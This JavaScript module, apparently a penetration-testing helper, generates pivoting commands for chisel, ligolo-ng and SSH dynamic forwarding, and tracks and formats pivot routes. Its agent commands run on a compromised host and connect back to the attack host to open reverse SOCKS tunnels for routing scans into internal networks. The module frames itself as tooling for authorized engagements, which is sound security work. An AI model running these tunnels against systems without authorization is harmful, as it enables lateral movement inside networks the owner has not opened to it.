// pivot.js — generate pivoting/tunneling commands and track routes for an authorized engagement

// Build chisel reverse-socks commands
function buildChisel({ lhost, lport }) {
  return {
    listener: `chisel server -p ${lport} --reverse`,
    agent: `./chisel client ${lhost}:${lport} R:socks`,
    steps: [
      "Start the chisel server (listener) on your attack host.",
      "Run the chisel client (agent) on the compromised host to open a reverse SOCKS tunnel.",
      "Add `socks5 127.0.0.1 1080` to /etc/proxychains.conf.",
      "Route tools through the tunnel, e.g. `proxychains nmap -sT ...`.",
    ],
  };
}

// Build ligolo-ng commands
function buildLigolo({ lhost, lport, targetNet }) {
  const subnet = targetNet || "<target-subnet>";
  return {
    listener: `./proxy -selfcert -laddr 0.0.0.0:${lport}`,
    agent: `./agent -connect ${lhost}:${lport} -ignore-cert`,
    steps: [
      "On the attack host create the tun interface: `sudo ip tuntap add user $USER mode tun ligolo`.",
      "Bring it up: `sudo ip link set ligolo up`.",
      `Add the route to the target network: ip route add ${subnet} dev ligolo`,
      "In the ligolo proxy console pick the session and run `start` to enable the tunnel.",
    ],
  };
}

// Build ssh dynamic-port-forward commands
function buildSsh({ lhost }) {
  return {
    listener: "(none)",
    agent: `ssh -D 1080 -N user@${lhost}`,
    steps: [
      "ssh -D opens a local SOCKS proxy on 127.0.0.1:1080.",
      "Add `socks5 127.0.0.1 1080` to /etc/proxychains.conf and prefix tools with `proxychains`.",
    ],
  };
}

// Dispatch to the requested tool, default to chisel
function generate({ tool, lhost, lport, targetNet }) {
  switch (tool) {
    case "ligolo":
      return buildLigolo({ lhost, lport, targetNet });
    case "ssh":
      return buildSsh({ lhost });
    case "chisel":
      return buildChisel({ lhost, lport });
    default:
      return buildChisel({ lhost, lport });
  }
}

// Append a route entry without mutating the input array
function trackRoute(routes, entry) {
  const existing = routes || [];
  const next = {
    via: entry?.via,
    subnet: entry?.subnet,
    at: new Date().toISOString(),
  };
  return existing.concat([next]);
}

// Render routes as a multi-line string
function formatRoutes(routes) {
  const list = routes || [];
  if (!list.length) {
    return "PIVOT ROUTES:\n  none";
  }
  const lines = list.map((r) => `  ${r?.subnet} via ${r?.via}`);
  return `PIVOT ROUTES:\n${lines.join("\n")}`;
}

module.exports = {
  generate,
  trackRoute,
  formatRoutes,
};
